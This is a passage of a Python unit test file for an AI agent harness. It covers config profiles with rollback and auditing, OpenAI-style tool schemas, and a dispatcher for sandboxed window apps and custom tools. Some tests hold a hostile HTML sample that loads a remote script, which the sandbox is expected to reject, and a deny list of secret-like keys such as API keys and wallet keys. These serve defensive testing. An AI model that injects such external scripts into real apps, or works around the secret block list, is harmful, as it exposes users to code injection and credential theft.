        r4 = mgr.set_value(
            section="tool_presets",
            key="builder",
            value=["harness_build_window_app", "harness_create_tool"],
            reason="builder preset",
        )
        self.assertEqual(r4["revision"], 4)

        # Revision 5: create & activate a second profile cloned from default
        r5 = mgr.create_profile("research", clone_from="default", activate=True, reason="research mode")
        self.assertEqual(r5["revision"], 5)
        self.assertEqual(r5["active_profile"], "research")

        # Revision 6: mutate active research profile
        r6 = mgr.set_value(
            section="preferred_models",
            key="coding",
            value="qwen4-fast-draft",
            reason="test fast draft",
        )
        self.assertEqual(r6["revision"], 6)
        self.assertEqual(mgr.get_profile()["preferred_models"]["coding"], "qwen4-fast-draft")
        self.assertEqual(mgr.get_profile("default")["preferred_models"]["coding"], "qwen4-35b-a3b")

        # Check atomic file and audit log exist with strict LF
        env_file = self.root / AGENT_ENV_FILENAME
        audit_file = self.root / AGENT_ENV_AUDIT_FILENAME
        self.assertTrue(env_file.is_file())
        self.assertTrue(audit_file.is_file())
        self.assertEqual(env_file.read_bytes().count(b"\r"), 0)
        self.assertEqual(audit_file.read_bytes().count(b"\r"), 0)

        audit_entries = mgr.get_audit_log()
        self.assertEqual(len(audit_entries), 6)
        self.assertEqual(audit_entries[-1]["action"], "set")
        self.assertEqual(audit_entries[-1]["revision"], 6)

        # Rollback 1 step (to revision 5: research profile still active, coding model restored to qwen4-35b-a3b)
        rb1 = mgr.rollback(reason="revert draft experiment")
        self.assertEqual(rb1["rolled_back_to"], 5)
        self.assertEqual(rb1["revision"], 7)
        self.assertEqual(rb1["active_profile"], "research")
        self.assertEqual(rb1["profile"]["preferred_models"]["coding"], "qwen4-35b-a3b")

        # Rollback explicitly to revision 1 (default profile, only coding model set, no pinned apps yet)
        rb2 = mgr.rollback(target_revision=1, reason="restore rev 1")
        self.assertEqual(rb2["rolled_back_to"], 1)
        self.assertEqual(rb2["active_profile"], "default")
        self.assertEqual(rb2["profile"]["preferred_models"]["coding"], "qwen4-35b-a3b")
        self.assertEqual(rb2["profile"]["workspace_aliases"], {})
        self.assertEqual(rb2["profile"]["pinned_window_apps"], [])

        # Audit log captured both rollbacks
        audit_after = mgr.get_audit_log()
        self.assertEqual(len(audit_after), 8)
        self.assertEqual(audit_after[-1]["action"], "rollback")
        self.assertEqual(audit_after[-1]["detail"]["rolled_back_to"], 1)

    def test_env_blocks_secrets_and_corrupt_overwrite_fail_closed(self) -> None:
        mgr = AgentEnvManager(self.root)
        for bad_key in ("api_key", "wallet_wif", "smtp_password", "auth_token", "my_secret"):
            with self.subTest(key=bad_key):
                with self.assertRaises(ValueError):
                    mgr.set_value(section="custom", key=bad_key, value="nope")

        # Cannot delete default profile
        with self.assertRaises(ValueError):
            mgr.delete_profile("default")

        # Corrupt agent_env.json refuses to overwrite on mutation
        (self.root / AGENT_ENV_FILENAME).write_text("{corrupt json", encoding="utf-8")
        with self.assertRaises(ValueError):
            mgr.set_value(section="custom", key="theme_pref", value="dark")


# ---------------------------------------------------------------------------
# 7. OpenAI Tool Schemas & Unified Dispatcher End-to-End
# ---------------------------------------------------------------------------
class BuilderToolSchemaAndDispatcherTests(_TempStateTestCase):
    def test_openai_schemas_shape_and_end_to_end_dispatch(self) -> None:
        schemas = get_app_and_tool_builder_schemas()
        names = [s["function"]["name"] for s in schemas]
        for expected in BUILDER_TOOL_NAMES:
            self.assertIn(expected, names)
        for s in schemas:
            self.assertEqual(s["type"], "function")
            fn = s["function"]
            self.assertTrue(fn["description"].strip())
            self.assertEqual(fn["parameters"]["type"], "object")
            self.assertIsInstance(fn["parameters"]["properties"], dict)
            self.assertIsInstance(fn["parameters"]["required"], list)

        # 1. Build a starter app via dispatcher
        r_app = dispatch_builder_tool(
            "harness_build_window_app",
            {"action": "starter", "template": "synth", "app_id": "my-synth"},
            self.root,
        )
        self.assertTrue(r_app["ok"])
        self.assertEqual(r_app["rendered"]["sandbox"], WINDOW_APP_SANDBOX)
        self.assertEqual(r_app["ui_event"]["kind"], "window_app")

        # 2. Hostile app via dispatcher returns actionable error dict (never crashes)
        r_evil = dispatch_builder_tool(
            "harness_build_window_app",
            {
                "action": "create",
                "app_id": "bad-app",
                "title": "Bad",
                "html": '<script src="https://cdn.example.com/x.js"></script>',
            },
            self.root,
        )
        self.assertFalse(r_evil["ok"])
        self.assertIn("violations", r_evil)

        # 3. List apps via dispatcher
        r_list = dispatch_builder_tool(
            "harness_list_window_apps",
            {"include_starters": True},
            self.root,
        )
        self.assertTrue(r_list["ok"])
        self.assertEqual(r_list["count"], 1)
        self.assertIn("studio_3d", r_list["starters"])

        # 4. Create & invoke custom Python tool via dispatcher (and direct ext_* dispatch)
        r_tool = dispatch_builder_tool(
            "harness_create_tool",
            {
                "action": "create",
                "name": "word_freq",
                "description": "Count word frequency",
                "code": (
                    "from collections import Counter\n"
                    "def run(args):\n"
                    "    words = str(args.get('text', '')).lower().split()\n"
                    "    return {'counts': dict(Counter(words)), 'total': len(words)}\n"
                ),
                "parameters": {"text": {"type": "string"}},
                "required": ["text"],
                "test_cases": [
                    {"args": {"text": "hi hi helix"}, "expected": {"counts": {"hi": 2, "helix": 1}, "total": 3}}
                ],
            },
            self.root,
        )
        self.assertTrue(r_tool["ok"])
        self.assertEqual(r_tool["exposed_name"], "ext_word_freq")

        # Dynamic schema export includes ext_word_freq
        dyn_schemas = get_app_and_tool_builder_schemas(self.root, include_custom_tools=True)
        self.assertIn("ext_word_freq", [s["function"]["name"] for s in dyn_schemas])

        # Invoke via harness_run_custom_tool AND via direct ext_word_freq
        r_run = dispatch_builder_tool(
            "harness_run_custom_tool",
            {"name": "ext_word_freq", "args": {"text": "a b a"}},
            self.root,
        )
        self.assertTrue(r_run["ok"])
        self.assertEqual(r_run["result"], {"counts": {"a": 2, "b": 1}, "total": 3})

        r_direct = dispatch_builder_tool("ext_word_freq", {"text": "x x x"}, self.root)
        self.assertTrue(r_direct["ok"])
        self.assertEqual(r_direct["result"]["total"], 3)

        # 5. Manage env + rollback via dispatcher
        r_env_set = dispatch_builder_tool(
            "harness_manage_env",
            {"action": "pin_app", "app_id": "my-synth", "reason": "pin synth"},
            self.root,
        )
        self.assertTrue(r_env_set["ok"])
        r_env_rb = dispatch_builder_tool(
            "harness_manage_env",
            {"action": "rollback", "reason": "undo pin"},
            self.root,
        )
        self.assertTrue(r_env_rb["ok"])
        self.assertEqual(r_env_rb["profile"]["pinned_window_apps"], [])

        # 6. 3D model create + describe via dispatcher
        r_3d = dispatch_builder_tool(
            "harness_3d_model",
            {"action": "create", "model_id": "demo-cyl", "primitive": "cylinder", "params": {"radius": 0.5, "height": 2.0}},
            self.root,
        )
        self.assertTrue(r_3d["ok"])
        self.assertTrue(r_3d["metrics"]["is_watertight"])
        self.assertEqual(r_3d["ui_event"]["kind"], "studio_3d")

        # 7. Script, terminal, and workspace window dispatchers
        r_script = dispatch_builder_tool(
            "harness_open_script_window",
            {"filename": "run.py", "code": "print('ok')\n"},
            self.root,
        )
        self.assertTrue(r_script["ok"])
        self.assertEqual(r_script["ui_event"]["kind"], "script_popup")

        r_term = dispatch_builder_tool(
            "harness_open_terminal_window",
            {"command": "python run.py", "output": "ok\n", "exit_code": 0},
            self.root,
        )
        self.assertTrue(r_term["ok"])
        self.assertEqual(r_term["ui_event"]["kind"], "terminal_popup")

        r_plot = dispatch_builder_tool(
            "harness_open_workspace_window",
            {
                "kind": "data_plotter",
                "title": "Loss Curve",
                "payload": {"series": [{"name": "train", "y": [1.0, 0.5, 0.25]}]},
            },
            self.root,
        )
        self.assertTrue(r_plot["ok"])
        self.assertEqual(r_plot["ui_event"]["kind"], "data_plotter")


if __name__ == "__main__":
    unittest.main()
